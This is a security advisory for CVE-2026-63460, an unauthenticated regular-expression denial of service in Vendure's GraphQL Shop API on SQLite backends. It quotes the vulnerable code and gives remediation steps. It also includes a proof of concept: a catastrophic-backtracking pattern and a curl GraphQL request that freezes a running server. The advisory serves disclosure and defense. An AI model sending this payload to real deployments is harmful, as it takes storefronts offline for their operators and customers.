---
id: "ghsa-jgm3-qmp2-c4p7"
title: "GHSA-jgm3-qmp2-c4p7: Vendure: Unauthenticated ReDoS via `regex` filter on SQLite backends"
aliases:
  - "GHSA-jgm3-qmp2-c4p7"
  - "CVE-2026-63460"
order: 79739082
ghsa:
  id: "GHSA-jgm3-qmp2-c4p7"
  severity: "HIGH"
  published: "2026-09-17T14:49:56Z"
  modified: "2026-09-25T17:31:05Z"
  ecosystems:
    - "npm"
  packages:
    - "@vendure/core"
  cwes:
    - "CWE-1333"
---

# GHSA-jgm3-qmp2-c4p7: Vendure: Unauthenticated ReDoS via \`regex\` filter on SQLite backends

| Field | Value |
| --- | --- |
| Advisory | GHSA-jgm3-qmp2-c4p7 |
| Aliases | CVE-2026-63460 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-1333](https://cwe.mitre.org/data/definitions/1333.html) |
| Published | 2026-09-17T14:49:56Z |
| Modified | 2026-09-25T17:31:05Z |
| Reviewed by GitHub | 2026-09-17T14:49:56Z |
| Published by NVD | 2026-09-17T15:16:49Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @vendure/core | introduced 0, fixed 3.6.5 | \<= 3.6.4 |

## Details

##### Summary

> [!IMPORTANT] 
> Only instances running on the SQLite driver (better-sqlite3) are affected; SQLite is usually used in development/testing backend, so production deployments on PostgreSQL or MySQL/MariaDB are unaffected.

The `StringOperators.regex` filter exposed on the public Shop GraphQL API is evaluated inside the Node.js event loop via a synchronous SQLite user-defined function (UDF). Supplying a catastrophically backtracking pattern blocks the entire event loop, causing a complete denial of service with no authentication required.

---

##### Details

Vendure registers a JavaScript UDF so that SQLite can handle the `REGEXP` operator:

**`packages/core/src/service/helpers/list-query-builder/list-query-builder.ts` lines 917–931**
```ts
private registerSQLiteRegexpFunction() {
    const regexpFn = (pattern: string, value: string) => {
        const result = new RegExp(`${pattern}`, 'i').test(value);  // user-controlled pattern
        return result ? 1 : 0;
    };
    if (dbType === 'better-sqlite3') {
        driver.databaseConnection.function('regexp', regexpFn);
    }
    if (dbType === 'sqljs') {
        driver.databaseConnection.create_function('regexp', regexpFn);
    }
}
```

The `pattern` argument is the raw value of `StringOperators.regex` submitted by the caller. No length limit, timeout, or safe-regex validation is applied before constructing `new RegExp(pattern)`.

**`packages/core/src/service/helpers/list-query-builder/parse-filter-params.ts` lines 321–325**
```ts
case 'regex':
    return {
        clause: getRegexpClause(fieldName, argIndex, dbType),
        parameters: { [`arg${argIndex}`]: operand },  // operand = raw user input
    };
```

The `products` resolver in `packages/core/src/api/resolvers/shop/shop-products.resolver.ts` carries **no `@Allow` decorator**, and the access control strategy treats an empty permission set as publicly accessible:

**`packages/core/src/config/auth/default-entity-access-control-strategy.ts` lines 49–52**
```ts
async canAccess(ctx: RequestContext, permissions: Permission[]): Promise<boolean> {
    if (permissions.length === 0) {
        return true;   // no @Allow → public
    }
    ...
}
```

The three conditions together — user-controlled regex, synchronous JS UDF on the event loop, unauthenticated access — create a complete unauthenticated DoS path.

Affected database drivers: `better-sqlite3`, `sqljs`.  
MySQL/MariaDB and PostgreSQL delegate the pattern to the database engine (those engines have their own exposure characteristics but do not block the Node.js event loop).

---

##### PoC

image
[poc.zip](https://github.com/user-attachments/files/28752976/poc.zip)
[poc-redos.js](https://github.com/user-attachments/files/28753000/poc-redos.js)

**Prerequisites:** Node.js ≥ 18. No account, no server, no dependencies.

**Step 1 — save the following as `poc-redos.js`:**

```js
// Exact code from list-query-builder.ts:918-919
const PATTERN = '(a+)+$';
const VALUE   = 'a'.repeat(28) + 'b';
console.log('[*] pattern:', PATTERN, '  value:', VALUE);
console.log('[*] Starting (server would be unresponsive from this point)...');
const start = Date.now();
const result = new RegExp(`${PATTERN}`, 'i').test(VALUE);
console.log('[+] elapsed:', Date.now() - start, 'ms  result:', result);
```

**Step 2 — run it:**
```cmd
node poc-redos.js
```

**Expected output (verified on Node.js v24.14.0):**
```
[*] pattern: (a+)+$   value: aaaaaaaaaaaaaaaaaaaaaaaaaaaab
[*] Starting (server would be unresponsive from this point)...
[+] elapsed: 19755 ms  result: false
```

A 29-character input causes ~20 seconds of CPU spin. Inside a live Vendure server this same code runs synchronously in the SQLite UDF on the Node.js event loop — the process cannot handle any other request for the entire duration.

**Step 3 — GraphQL payload (against a running Vendure instance with `better-sqlite3` or `sqljs` driver):**
```cmd
curl -s -X POST http://localhost:3000/shop-api -H "Content-Type: application/json" -d "{\"query\":\"{ products(options:{filter:{name:{regex:\\\"(a+)+$\\\"}}}) { items { id } } }\"}" --max-time 60
```

*No test account is needed. The `products` query is publicly accessible.*

---

##### Impact

**Vulnerability type:** Regular Expression Denial of Service (ReDoS)

**Who is impacted:**
- Any Vendure deployment running with a `better-sqlite3` or `sqljs` database driver (typical for development environments and single-server small deployments created via `@vendure/create`).
- Any unauthenticated internet user can trigger the attack — no credentials, no API key, no session.
- A single malicious HTTP request blocks the Node.js event loop, making the entire storefront and admin panel unresponsive until the regex engine times out (which may take tens of seconds to minutes depending on the host CPU and pattern chosen).
- Repeated requests constitute a sustained DoS requiring no more bandwidth than a single HTTP request per CPU-second.

---

##### Fix

1. **Validate the regex before constructing it.** Reject patterns that are known to cause catastrophic backtracking using a safe-regex library (e.g. `safe-regex2` or `recheck`) before passing them to `new RegExp()`.

2. **Enforce a maximum pattern length.** Reject `StringOperators.regex` values exceeding a reasonable limit (e.g. 100 characters) at the GraphQL validation layer.

3. **Run the UDF in a worker thread.** Move `regexpFn` off the main event loop by executing it in a `worker_threads` context with an `AbortSignal` timeout so a hung regex cannot block the server.

4. **Require authentication for filtered list queries.** Add `@Allow(Permission.Authenticated)` to `ShopProductsResolver.products` (and other filterable list queries) if anonymous product browsing is not a business requirement, as a defence-in-depth measure.

---

## References

- WEB: <https://github.com/vendurehq/vendure/security/advisories/GHSA-jgm3-qmp2-c4p7>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-63460>
- WEB: <https://github.com/vendurehq/vendure/commit/f74cbbb0b9a50b5b0131822835fe7ee9b71b42c9>
- PACKAGE: <https://github.com/vendurehq/vendure>
- WEB: <https://github.com/vendurehq/vendure/releases/tag/v3.6.5>
